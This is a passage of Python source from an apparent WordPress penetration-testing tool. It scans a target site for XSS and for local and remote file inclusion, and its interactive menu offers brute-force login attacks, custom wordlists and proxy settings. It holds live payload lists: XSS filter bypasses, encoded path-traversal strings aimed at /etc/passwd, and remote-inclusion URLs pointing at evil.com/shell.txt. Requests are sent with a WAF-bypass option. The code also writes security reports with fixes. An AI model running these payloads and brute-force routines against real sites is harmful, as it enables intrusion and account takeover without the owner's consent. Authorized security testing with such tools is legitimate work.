                                                 f"Payload reflected: {payload[:50]}...")
                                self.add_critical_issue(f"XSS (Reflected) in parameter '{param}'", test_url)
                                vulnerabilities_found += 1
                                break
                            
                            # Check for script execution context
                            if '<script>' in payload.lower() and '</script>' in response.text.lower():
                                self.print_result("WARNING",
                                                 f"Possible XSS in '{param}'",
                                                 test_url,
                                                 "Script tags found in response")
                            
                            # Check for event handlers in response
                            if 'onerror=' in response.text.lower() or 'onload=' in response.text.lower():
                                self.print_result("WARNING",
                                                 f"Event handlers found in '{param}' response",
                                                 test_url,
                                                 "Potential XSS vector")
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No XSS vulnerabilities detected")
            return False
        
        return True
    
    def load_xss_payloads(self):
        """Load XSS payloads categorized by type"""
        return {
            'basic': [
                '<script>alert("XSS")</script>',
                '<img src=x onerror=alert("XSS")>',
                '<svg/onload=alert("XSS")>',
            ],
            'event_handlers': [
                '<img src=x onerror=alert(1)>',
                '<body onload=alert(1)>',
                '<input onfocus=alert(1) autofocus>',
                '<iframe onload=alert(1)>',
            ],
            'javascript_uri': [
                'javascript:alert(1)',
                'javascript:alert(document.domain)',
                'javascript:prompt(1)',
            ],
            'svg': [
                '<svg><script>alert(1)</script></svg>',
                '<svg><g onload="alert(1)"></g></svg>',
            ],
            'bypass': [
                '<scr<script>ipt>alert(1)</scr</script>ipt>',
                '<img src="x" onerror="alert`1`">',
                '<svg><script>alert&#40;1&#41</script></svg>',
            ]
        }
    
    def advanced_file_inclusion_test(self):
        """Advanced File Inclusion testing"""
        self.print_test_header("Advanced File Inclusion", "Testing LFI/RFI with bypass techniques")
        
        # LFI payloads
        lfi_payloads = [
            '../../../../etc/passwd',
            '....//....//....//etc/passwd',
            '../etc/passwd',
            '..%2f..%2f..%2fetc%2fpasswd',
            'php://filter/convert.base64-encode/resource=../../../../etc/passwd',
            '/etc/passwd%00',
            '../../../../etc/passwd' + ('/' * 4096),
            '..%252f..%252f..%252fetc%252fpasswd',
            '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
        ]
        
        # RFI payloads
        rfi_payloads = [
            'http://evil.com/shell.txt',
            'http://evil.com/shell.txt?',
            'http://evil.com/shell.txt%00',
            '\\\\evil.com\\shell.txt',
            '//evil.com/shell.txt',
        ]
        
        test_params = ['file', 'page', 'load', 'include', 'path', 'doc']
        vulnerabilities_found = 0
        
        for param in test_params:
            # Test LFI
            for payload in lfi_payloads[:5]:
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.advanced_request(test_url, timeout=5, bypass_waf=True)
                
                if response and response.status_code == 200:
                    if 'root:' in response.text or 'daemon:' in response.text:
                        self.print_result("CRITICAL",
                                         f"LFI vulnerability in parameter '{param}'",
                                         test_url,
                                         f"Payload: {payload}")
                        self.add_critical_issue(f"LFI in parameter '{param}'", test_url)
                        vulnerabilities_found += 1
                        break
            
            # Test RFI
            for payload in rfi_payloads[:3]:
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.advanced_request(test_url, timeout=5, bypass_waf=True)
                
                if response and response.status_code == 200:
                    if 'evil.com' in response.text or 'hacked' in response.text.lower():
                        self.print_result("CRITICAL",
                                         f"RFI vulnerability in parameter '{param}'",
                                         test_url,
                                         f"Payload: {payload}")
                        self.add_critical_issue(f"RFI in parameter '{param}'", test_url)
                        vulnerabilities_found += 1
                        break
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No File Inclusion vulnerabilities detected")
            return False
        
        return True
    
    def load_wordlists(self, username_file=None, password_file=None):
        """Load username and password wordlists"""
        # Load usernames
        if username_file and os.path.exists(username_file):
            try:
                with open(username_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.username_list = [line.strip() for line in f 
                                         if line.strip() and not line.startswith('#')]
                self.print_result("SUCCESS", 
                                f"Loaded {len(self.username_list)} usernames from {username_file}")
            except Exception as e:
                self.print_result("FAILED", f"Error loading username list: {str(e)}")
                self.load_default_wordlists()
        else:
            self.load_default_wordlists()
        
        # Load passwords
        if password_file and os.path.exists(password_file):
            try:
                with open(password_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.password_list = [line.strip() for line in f 
                                         if line.strip() and not line.startswith('#')]
                self.print_result("SUCCESS", 
                                f"Loaded {len(self.password_list)} passwords from {password_file}")
            except Exception as e:
                self.print_result("FAILED", f"Error loading password list: {str(e)}")
                self.load_default_wordlists(load_passwords=True)
        else:
            self.load_default_wordlists(load_passwords=True)
        
        # Remove duplicates
        self.username_list = list(set(self.username_list))
        self.password_list = list(set(self.password_list))
        
        self.print_result("INFO", 
                         f"Total credentials to test: {len(self.username_list) * len(self.password_list):,}",
                         "", f"Usernames: {len(self.username_list)}, Passwords: {len(self.password_list)}")
    
    def load_default_wordlists(self, load_passwords=False):
        """Load default wordlists"""
        if not load_passwords:
            # Load default usernames
            default_user_file = os.path.join(self.wordlists_dir, "advanced_usernames.txt")
            if os.path.exists(default_user_file):
                with open(default_user_file, 'r', encoding='utf-8') as f:
                    self.username_list = [line.strip() for line in f if line.strip()]
                self.print_result("INFO", f"Loaded {len(self.username_list)} default usernames")
            else:
                self.username_list = ['admin', 'administrator', 'wordpress', 'wpadmin']
                self.print_result("WARNING", "Using minimal username list")
        else:
            # Load default passwords
            default_pass_file = os.path.join(self.wordlists_dir, "advanced_passwords.txt")
            if os.path.exists(default_pass_file):
                with open(default_pass_file, 'r', encoding='utf-8') as f:
                    self.password_list = [line.strip() for line in f if line.strip()]
                self.print_result("INFO", f"Loaded {len(self.password_list)} default passwords")
            else:
                self.password_list = ['admin', 'password', '123456', 'admin123']
                self.print_result("WARNING", "Using minimal password list")
    
    def add_critical_issue(self, issue, url=""):
        """Add critical issue to results"""
        self.results["critical_issues"].append({
            "issue": issue,
            "url": url,
            "timestamp": datetime.now().isoformat()
        })
    
    def run_comprehensive_scan(self):
        """Run comprehensive security scan"""
        self.print_banner()
        
        self.results["scan_info"]["start_time"] = datetime.now().isoformat()
        start_time = time.time()
        
        print(f"{Fore.CYAN}[*] Starting comprehensive WordPress security scan...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Target: {self.base_url}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Advanced Bypass Techniques: Enabled{Style.RESET_ALL}\n")
        
        # Run all security tests
        tests = [
            ("WordPress Detection", self.detect_wordpress),
            ("Login Page Security", self.test_login_page_security),
            ("Username Enumeration", self.username_enumeration_test),
            ("SQL Injection Test", self.advanced_sql_injection_test),
            ("XSS Test", self.advanced_xss_test),
            ("File Inclusion Test", self.advanced_file_inclusion_test),
        ]
        
        for test_name, test_func in tests:
            try:
                test_func()
                time.sleep(0.5)  # Small delay between tests
            except KeyboardInterrupt:
                self.print_result("WARNING", f"Test interrupted by user: {test_name}")
                break
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")
        
        # Record scan duration
        self.results["scan_info"]["end_time"] = datetime.now().isoformat()
        self.results["scan_info"]["duration"] = time.time() - start_time
        
        # Generate reports
        self.generate_reports()
    
    def generate_reports(self):
        """Generate comprehensive reports"""
        self.print_test_header("Generating Reports", "Creating security assessment reports")
        
        # Calculate security score
        self.calculate_security_score()
        
        # Generate recommendations
        self.generate_recommendations()
        
        # Save reports
        self.save_text_report()
        
        # Display summary
        self.display_summary()
    
    def calculate_security_score(self):
        """Calculate overall security score"""
        total_possible = 100
        score = total_possible
        
        # Deduct for critical issues (20 points each)
        score -= len(self.results["critical_issues"]) * 20
        
        # Deduct for failed tests (10 points each)
        score -= self.stats["failed"] * 10
        
        # Deduct for warnings (5 points each)
        score -= self.stats["warnings"] * 5
        
        # Add bonus for passed tests (2 points each, max 20)
        bonus = min(self.stats["passed"], 10) * 2
        score += bonus
        
        # Ensure score is within reasonable bounds
        score = max(0, min(100, score))
        
        self.results["security_score"] = round(score, 1)
        
        # Calculate grade
        if score >= 90:
            grade = "A+ 🟢"
        elif score >= 80:
            grade = "A 🟢"
        elif score >= 70:
            grade = "B 🟡"
        elif score >= 60:
            grade = "C 🟡"
        elif score >= 50:
            grade = "D 🟠"
        else:
            grade = "F 🔴"
        
        self.results["security_grade"] = grade
    
    def generate_recommendations(self):
        """Generate security recommendations based on findings"""
        recommendations = []
        
        # Critical issues
        if self.results["critical_issues"]:
            critical_count = len(self.results["critical_issues"])
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": f"Immediately address {critical_count} critical issue(s)",
                "action": "Review and fix all critical vulnerabilities from the report",
                "impact": "HIGH"
            })
        
        # Valid credentials found
        if self.results["brute_force_results"]["successful_logins"]:
            cred_count = len(self.results["brute_force_results"]["successful_logins"])
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": f"Change {cred_count} compromised password(s) immediately",
                "action": "Use strong, unique passwords and enable Two-Factor Authentication (2FA)",
                "impact": "CRITICAL"
            })
        
        # Valid usernames found
        if self.results["brute_force_results"]["valid_usernames_found"]:
            user_count = len(self.results["brute_force_results"]["valid_usernames_found"])
            recommendations.append({
                "priority": "HIGH",
                "recommendation": f"Review {user_count} discovered username(s)",
                "action": "Consider changing usernames or implementing additional authentication measures",
                "impact": "HIGH"
            })
        
        # Brute force protection
        if not self.results["brute_force_results"]["rate_limiting"]:
            recommendations.append({
                "priority": "HIGH",
                "recommendation": "Implement login attempt limiting",
                "action": "Install Wordfence, Sucuri, or iThemes Security plugin",
                "impact": "HIGH"
            })
        
        # SQL Injection vulnerabilities
        sql_vulns = [issue for issue in self.results["critical_issues"] if "SQLi" in issue["issue"]]
        if sql_vulns:
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": "Fix SQL Injection vulnerabilities",
                "action": "Implement prepared statements and input validation",
                "impact": "CRITICAL"
            })
        
        # XSS vulnerabilities
        xss_vulns = [issue for issue in self.results["critical_issues"] if "XSS" in issue["issue"]]
        if xss_vulns:
            recommendations.append({
                "priority": "HIGH",
                "recommendation": "Fix Cross-Site Scripting vulnerabilities",
                "action": "Implement output encoding and Content Security Policy (CSP)",
                "impact": "HIGH"
            })
        
        # File inclusion vulnerabilities
        fi_vulns = [issue for issue in self.results["critical_issues"] if "LFI" in issue["issue"] or "RFI" in issue["issue"]]
        if fi_vulns:
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": "Fix File Inclusion vulnerabilities",
                "action": "Restrict file inclusion paths and disable dangerous PHP functions",
                "impact": "CRITICAL"
            })
        
        # Username enumeration
        if self.results["brute_force_results"]["valid_usernames_found"]:
            recommendations.append({
                "priority": "MEDIUM",
                "recommendation": "Prevent username enumeration",
                "action": "Use generic error messages and limit author archive access",
                "impact": "MEDIUM"
            })
        
        # General recommendations
        recommendations.extend([
            {
                "priority": "HIGH",
                "recommendation": "Keep WordPress core, themes, and plugins updated",
                "action": "Enable automatic updates or update manually regularly",
                "impact": "HIGH"
            },
            {
                "priority": "MEDIUM",
                "recommendation": "Implement Web Application Firewall (WAF)",
                "action": "Consider Cloudflare, Sucuri, or Wordfence firewall",
                "impact": "MEDIUM"
            },
            {
                "priority": "MEDIUM",
                "recommendation": "Regular security audits",
                "action": "Schedule monthly security scans and penetration tests",
                "impact": "MEDIUM"
            },
            {
                "priority": "LOW",
                "recommendation": "Security headers implementation",
                "action": "Add security headers to .htaccess or web server configuration",
                "impact": "LOW"
            }
        ])
        
        self.results["recommendations"] = recommendations
    
    def save_text_report(self):
        """Generate and save comprehensive text report"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        txt_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.txt")
        
        try:
            with open(txt_file, 'w', encoding='utf-8') as f:
                # Header
                f.write("=" * 80 + "\n")
                f.write("WORDPRESS SECURITY ASSESSMENT REPORT\n")
                f.write("=" * 80 + "\n\n")
                
                # Basic Information
                f.write("BASIC INFORMATION\n")
                f.write("-" * 40 + "\n")
                f.write(f"Target URL: {self.base_url}\n")
                f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Security Score: {self.results['security_score']}% ({self.results.get('security_grade', 'N/A')})\n")
                f.write(f"Scan Duration: {self.results['scan_info']['duration']:.1f} seconds\n")
                f.write(f"Tool Version: WordPress Ultimate Security Tester v5.0\n\n")
                
                # WordPress Information
                f.write("WORDPRESS INFORMATION\n")
                f.write("-" * 40 + "\n")
                f.write(f"WordPress Detected: {'Yes' if self.results['wordpress_info']['detected'] else 'No'}\n")
                f.write(f"WordPress Version: {self.results['wordpress_info']['version'] or 'Not detected'}\n")
                f.write(f"Users Discovered: {len(self.results['wordpress_info']['users'])}\n")
                f.write(f"Valid Usernames Found: {len(self.results['wordpress_info'].get('valid_usernames', []))}\n\n")
                
                # Statistics
                f.write("SCAN STATISTICS\n")
                f.write("-" * 40 + "\n")
                f.write(f"Total Tests: {self.stats['total_tests']}\n")
                f.write(f"Tests Passed: {self.stats['passed']}\n")
                f.write(f"Tests Failed: {self.stats['failed']}\n")
                f.write(f"Tests Warning: {self.stats['warnings']}\n")
                f.write(f"Critical Issues: {self.stats['critical']}\n\n")
                
                # Critical Issues
                f.write("CRITICAL ISSUES\n")
                f.write("-" * 40 + "\n")
                if self.results["critical_issues"]:
                    for i, issue in enumerate(self.results["critical_issues"], 1):
                        f.write(f"{i}. {issue['issue']}\n")
                        if issue['url']:
                            f.write(f"   URL: {issue['url']}\n")
                        f.write(f"   Time: {issue.get('timestamp', 'N/A')}\n\n")
                else:
                    f.write("No critical issues found.\n\n")
                
                # Authentication Findings
                f.write("AUTHENTICATION FINDINGS\n")
                f.write("-" * 40 + "\n")
                if self.results["brute_force_results"]["successful_logins"]:
                    f.write("VALID CREDENTIALS FOUND:\n")
                    for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"], 1):
                        f.write(f"{i}. {cred}\n")
                    f.write(f"\nTotal Attempts: {self.results['brute_force_results']['attempts']}\n")
                    f.write(f"Failed Logins: {self.results['brute_force_results']['failed_logins']}\n")
                else:
                    f.write("No valid credentials found.\n")
                
                if self.results["brute_force_results"]["valid_usernames_found"]:
                    f.write(f"\nVALID USERNAMES DISCOVERED: {len(self.results['brute_force_results']['valid_usernames_found'])}\n")
                    for username in self.results["brute_force_results"]["valid_usernames_found"][:10]:
                        f.write(f"  • {username}\n")
                    if len(self.results["brute_force_results"]["valid_usernames_found"]) > 10:
                        f.write(f"  ... and {len(self.results['brute_force_results']['valid_usernames_found']) - 10} more\n")
                
                f.write(f"\nRate Limiting: {'Enabled' if self.results['brute_force_results']['rate_limiting'] else 'Not detected'}\n\n")
                
                # Recommendations
                f.write("RECOMMENDATIONS\n")
                f.write("-" * 40 + "\n")
                if self.results["recommendations"]:
                    for i, rec in enumerate(self.results["recommendations"], 1):
                        f.write(f"{i}. [{rec.get('priority', 'MEDIUM')}] {rec.get('recommendation', '')}\n")
                        f.write(f"   Action: {rec.get('action', '')}\n")
                        f.write(f"   Impact: {rec.get('impact', 'MEDIUM')}\n\n")
                else:
                    f.write("No specific recommendations.\n\n")
                
                # Detailed Findings
                f.write("DETAILED FINDINGS\n")
                f.write("-" * 40 + "\n")
                for category, items in self.results["security_tests"].items():
                    if items:
                        f.write(f"\n{category.upper().replace('_', ' ')}:\n")
                        for item in items[:5]:
                            f.write(f"  • {str(item)[:100]}\n")
                        if len(items) > 5:
                            f.write(f"  ... and {len(items) - 5} more findings\n")
                
                # Scan Information
                f.write("\nSCAN INFORMATION\n")
                f.write("-" * 40 + "\n")
                f.write(f"Start Time: {self.results['scan_info']['start_time']}\n")
                f.write(f"End Time: {self.results['scan_info']['end_time']}\n")
                f.write(f"Request Delay: {self.delay}s\n")
                f.write(f"Timeout: {self.timeout}s\n")
                f.write(f"User Agent: {self.user_agent[:50]}...\n")
                
                f.write("\n" + "=" * 80 + "\n")
                f.write("END OF REPORT\n")
                f.write("=" * 80 + "\n")
                f.write("\nGenerated by WordPress Ultimate Security Tester v5.0\n")
                f.write("For authorized security testing only\n")
            
            self.print_result("SUCCESS", f"Text report saved: {txt_file}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating text report: {str(e)}")
    
    def display_summary(self):
        """Display scan summary in terminal"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📊 SECURITY SCAN SUMMARY")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        # Security Score with color
        score = self.results["security_score"]
        if score >= 80:
            score_color = Fore.GREEN
            rating = "EXCELLENT 🟢"
        elif score >= 60:
            score_color = Fore.YELLOW
            rating = "GOOD 🟡"
        elif score >= 40:
            score_color = Fore.YELLOW
            rating = "FAIR 🟠"
        else:
            score_color = Fore.RED
            rating = "POOR 🔴"
        
        print(f"\n{Fore.WHITE}Security Score: {score_color}{score}% {rating}{Style.RESET_ALL}")
        print(f"{Fore.WHITE}Target: {Fore.CYAN}{self.base_url}{Style.RESET_ALL}")
        print(f"{Fore.WHITE}Duration: {Fore.CYAN}{self.results['scan_info']['duration']:.1f}s{Style.RESET_ALL}")
        print(f"{Fore.WHITE}WordPress: {Fore.CYAN}{'Detected' if self.results['wordpress_info']['detected'] else 'Not detected'}{Style.RESET_ALL}")
        if self.results["wordpress_info"]["version"]:
            print(f"{Fore.WHITE}Version: {Fore.CYAN}{self.results['wordpress_info']['version']}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}📈 Statistics:{Style.RESET_ALL}")
        print(f"  {Fore.GREEN}✓ Passed: {self.stats['passed']}{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}⚠ Warnings: {self.stats['warnings']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}✗ Failed: {self.stats['failed']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}🔥 Critical: {self.stats['critical']}{Style.RESET_ALL}")
        print(f"  {Fore.WHITE}Total Tests: {self.stats['total_tests']}{Style.RESET_ALL}")
        
        # Critical Issues
        if self.results["critical_issues"]:
            print(f"\n{Fore.RED}🚨 CRITICAL ISSUES ({len(self.results['critical_issues'])}):{Style.RESET_ALL}")
            for i, issue in enumerate(self.results["critical_issues"][:3], 1):
                print(f"  {Fore.RED}{i}. {issue['issue']}{Style.RESET_ALL}")
                if issue['url']:
                    print(f"     {Fore.CYAN}URL: {issue['url'][:60]}...{Style.RESET_ALL}")
            if len(self.results["critical_issues"]) > 3:
                print(f"  {Fore.YELLOW}... and {len(self.results['critical_issues']) - 3} more{Style.RESET_ALL}")
        
        # Found Credentials
        if self.results["brute_force_results"]["successful_logins"]:
            print(f"\n{Fore.RED}🔑 VALID CREDENTIALS FOUND:{Style.RESET_ALL}")
            for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"][:3], 1):
                print(f"  {Fore.RED}{i}. {cred}{Style.RESET_ALL}")
            if len(self.results["brute_force_results"]["successful_logins"]) > 3:
                print(f"  {Fore.YELLOW}... and {len(self.results['brute_force_results']['successful_logins']) - 3} more{Style.RESET_ALL}")
        
        # Valid Usernames Found
        if self.results["brute_force_results"]["valid_usernames_found"]:
            print(f"\n{Fore.YELLOW}👤 VALID USERNAMES FOUND:{Style.RESET_ALL}")
            for i, username in enumerate(self.results["brute_force_results"]["valid_usernames_found"][:3], 1):
                print(f"  {Fore.YELLOW}{i}. {username}{Style.RESET_ALL}")
            if len(self.results["brute_force_results"]["valid_usernames_found"]) > 3:
                print(f"  {Fore.YELLOW}... and {len(self.results['brute_force_results']['valid_usernames_found']) - 3} more{Style.RESET_ALL}")
        
        # Report files
        print(f"\n{Fore.GREEN}📁 Reports Generated:{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}• Text Report: {self.reports_dir}/security_report_*.txt{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}• Found Data: {self.found_dir}/ (credentials, usernames, etc.){Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}💡 Next Steps:{Style.RESET_ALL}")
        if self.results["critical_issues"]:
            print(f"  {Fore.RED}1. Address critical issues immediately{Style.RESET_ALL}")
        if self.results["brute_force_results"]["successful_logins"]:
            print(f"  {Fore.RED}2. Change all passwords immediately{Style.RESET_ALL}")
        if self.results["brute_force_results"]["valid_usernames_found"]:
            print(f"  {Fore.YELLOW}3. Review discovered usernames{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}4. Review the full report for details{Style.RESET_ALL}")
        print(f"  {Fore.GREEN}5. Implement recommendations to improve security{Style.RESET_ALL}")
        
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"Scan completed at {datetime.now().strftime('%H:%M:%S')}")
        print(f"{'='*80}{Style.RESET_ALL}")

    def interactive_menu(self):
        """Interactive menu system"""
        while True:
            print(f"\n{Fore.CYAN}{'='*80}")
            print(f"🔧 WORDPRESS ULTIMATE SECURITY TESTER v5.0")
            print(f"{'='*80}{Style.RESET_ALL}")
            
            menu_options = [
                ("1", "Run Comprehensive Security Scan", self.run_comprehensive_scan),
                ("2", "Advanced Brute Force Attack", self.advanced_brute_force_menu),
                ("3", "Test Specific Vulnerability", self.vulnerability_test_menu),
                ("4", "Username Enumeration Test", self.username_enumeration_test),
                ("5", "Load Custom Wordlists", self.wordlist_menu),
                ("6", "Configure Proxy Settings", self.proxy_config_menu),
                ("7", "View Current Results", self.view_results),
                ("8", "Generate Report", self.generate_reports),
                ("9", "Test Single Credential", self.test_single_credential_menu),
                ("10", "Scan Settings", self.scan_settings_menu),
                ("11", "Show All Commands with Examples", self.show_all_commands),
                ("0", "Exit", None)
            ]
            
            for option, text, _ in menu_options:
                print(f"{Fore.YELLOW}{option}. {Fore.WHITE}{text}{Style.RESET_ALL}")
            
            print(f"\n{Fore.CYAN}{'='*80}{Style.RESET_ALL}")
            
            choice = input(f"\n{Fore.GREEN}Select option (0-11): {Style.RESET_ALL}").strip()
            
            if choice == '0':
                print(f"\n{Fore.GREEN}[+] Exiting... Goodbye!{Style.RESET_ALL}")
                break
            
            for option, text, function in menu_options:
                if choice == option and function:
                    function()
                    break
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")

    def advanced_brute_force_menu(self):
        """Advanced brute force attack menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🔑 ADVANCED BRUTE FORCE ATTACK")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Configuration:{Style.RESET_ALL}")
        print(f"  Usernames: {len(self.username_list)} loaded")
        print(f"  Passwords: {len(self.password_list)} loaded")
        print(f"  Valid Usernames Found: {len(self.valid_usernames)}")
        print(f"  Proxy: {'Enabled' if self.proxy_list else 'Disabled'}")
        print(f"  Delay: {self.delay}s between requests")
        
        print(f"\n{Fore.YELLOW}Attack Modes:{Style.RESET_ALL}")
        modes = [
            ("1", "Full Attack (Username + Password lists)"),
            ("2", "Username List + Specific Password"),
            ("3", "Specific Username + Password List"),
            ("4", "Test Single Username/Password"),
            ("5", "Username Enumeration Only"),
            ("6", "Configure Attack Parameters"),
            ("7", "Back to Main Menu")
        ]
        
        for option, text in modes:
            print(f"{Fore.CYAN}{option}. {Fore.WHITE}{text}{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select mode (1-7): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            print(f"\n{Fore.YELLOW}[*] Mode: Full Attack (Username List + Password List){Style.RESET_ALL}")
            print(f"{Fore.CYAN}[*] Example: Testing {len(self.username_list)} usernames with {len(self.password_list)} passwords{Style.RESET_ALL}")
            self.advanced_brute_force_attack(mode="both")
        elif choice == '2':
            password = input(f"{Fore.YELLOW}Enter specific password: {Style.RESET_ALL}").strip()
            if password:
                print(f"\n{Fore.YELLOW}[*] Mode: Username List + Specific Password{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Example: Testing {len(self.username_list)} usernames with password: {password}{Style.RESET_ALL}")
                self.advanced_brute_force_attack(mode="username_only", specific_password=password)
            else:
                print(f"{Fore.RED}[!] Password required{Style.RESET_ALL}")
        elif choice == '3':
            username = input(f"{Fore.YELLOW}Enter specific username: {Style.RESET_ALL}").strip()
            if username:
                print(f"\n{Fore.YELLOW}[*] Mode: Specific Username + Password List{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Example: Testing username: {username} with {len(self.password_list)} passwords{Style.RESET_ALL}")
                self.advanced_brute_force_attack(mode="password_only", specific_username=username)
            else:
                print(f"{Fore.RED}[!] Username required{Style.RESET_ALL}")
        elif choice == '4':
            username = input(f"{Fore.YELLOW}Enter username: {Style.RESET_ALL}").strip()
            password = input(f"{Fore.YELLOW}Enter password: {Style.RESET_ALL}").strip()
            if username and password:
                print(f"\n{Fore.YELLOW}[*] Mode: Single Credential Test{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Testing: {username}:{password}{Style.RESET_ALL}")
                self.advanced_brute_force_attack(mode="single", 
                                                specific_username=username,
                                                specific_password=password)
            else:
                print(f"{Fore.RED}[!] Both username and password required{Style.RESET_ALL}")
        elif choice == '5':
            print(f"\n{Fore.YELLOW}[*] Running username enumeration only{Style.RESET_ALL}")
            self.username_enumeration_test()
        elif choice == '6':
            self.configure_attack_parameters()
        elif choice == '7':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def vulnerability_test_menu(self):
        """Vulnerability testing menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🔍 VULNERABILITY TESTING")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        vulnerabilities = [
            ("1", "SQL Injection Test", self.advanced_sql_injection_test),
            ("2", "XSS Test", self.advanced_xss_test),
            ("3", "File Inclusion Test", self.advanced_file_inclusion_test),
            ("4", "Run All Vulnerability Tests", self.run_all_vulnerability_tests),
            ("5", "Back to Main Menu", None)
        ]
        
        for option, text, _ in vulnerabilities:
            print(f"{Fore.CYAN}{option}. {Fore.WHITE}{text}{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select test (1-5): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            self.advanced_sql_injection_test()
        elif choice == '2':
            self.advanced_xss_test()
        elif choice == '3':
            self.advanced_file_inclusion_test()
        elif choice == '4':
            self.run_all_vulnerability_tests()
        elif choice == '5':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def run_all_vulnerability_tests(self):
        """Run all vulnerability tests"""
        self.print_test_header("All Vulnerability Tests", "Running complete vulnerability assessment")
        
        tests = [
            ("SQL Injection", self.advanced_sql_injection_test),
            ("XSS", self.advanced_xss_test),
            ("File Inclusion", self.advanced_file_inclusion_test),
        ]
        
        for test_name, test_func in tests:
            try:
                test_func()
                time.sleep(0.3)
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")

    def wordlist_menu(self):
        """Wordlist management menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📂 WORDLIST MANAGEMENT")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Wordlists:{Style.RESET_ALL}")
        print(f"  Usernames: {len(self.username_list)} entries")
        print(f"  Passwords: {len(self.password_list)} entries")
        print(f"  Valid Usernames: {len(self.valid_usernames)} discovered")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"{Fore.CYAN}1. {Fore.WHITE}Load Custom Username List{Style.RESET_ALL}")
        print(f"{Fore.CYAN}2. {Fore.WHITE}Load Custom Password List{Style.RESET_ALL}")
        print(f"{Fore.CYAN}3. {Fore.WHITE}Load Both Custom Lists{Style.RESET_ALL}")
        print(f"{Fore.CYAN}4. {Fore.WHITE}Use Default Wordlists{Style.RESET_ALL}")
        print(f"{Fore.CYAN}5. {Fore.WHITE}Show Current Lists{Style.RESET_ALL}")
        print(f"{Fore.CYAN}6. {Fore.WHITE}Back to Main Menu{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select option (1-6): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            user_file = input(f"{Fore.YELLOW}Enter username list file path: {Style.RESET_ALL}").strip()
            if user_file and os.path.exists(user_file):
                self.load_wordlists(username_file=user_file)
            else:
                print(f"{Fore.RED}[!] File not found: {user_file}{Style.RESET_ALL}")
        elif choice == '2':
            pass_file = input(f"{Fore.YELLOW}Enter password list file path: {Style.RESET_ALL}").strip()
            if pass_file and os.path.exists(pass_file):
                self.load_wordlists(password_file=pass_file)
            else:
                print(f"{Fore.RED}[!] File not found: {pass_file}{Style.RESET_ALL}")
        elif choice == '3':
            user_file = input(f"{Fore.YELLOW}Enter username list file path: {Style.RESET_ALL}").strip()
            pass_file = input(f"{Fore.YELLOW}Enter password list file path: {Style.RESET_ALL}").strip()
            
            if user_file and pass_file and os.path.exists(user_file) and os.path.exists(pass_file):
                self.load_wordlists(username_file=user_file, password_file=pass_file)
            else:
                if not os.path.exists(user_file):
                    print(f"{Fore.RED}[!] File not found: {user_file}{Style.RESET_ALL}")
                if not os.path.exists(pass_file):
                    print(f"{Fore.RED}[!] File not found: {pass_file}{Style.RESET_ALL}")
        elif choice == '4':
            self.load_wordlists()  # Load defaults
        elif choice == '5':
            print(f"\n{Fore.YELLOW}Current Usernames (first 20):{Style.RESET_ALL}")
            for i, user in enumerate(self.username_list[:20], 1):
                print(f"  {i:2d}. {user}")
            if len(self.username_list) > 20:
                print(f"  ... and {len(self.username_list) - 20} more")
            
            print(f"\n{Fore.YELLOW}Current Passwords (first 20):{Style.RESET_ALL}")
            for i, pwd in enumerate(self.password_list[:20], 1):
                print(f"  {i:2d}. {pwd}")
            if len(self.password_list) > 20:
                print(f"  ... and {len(self.password_list) - 20} more")
            
            if self.valid_usernames:
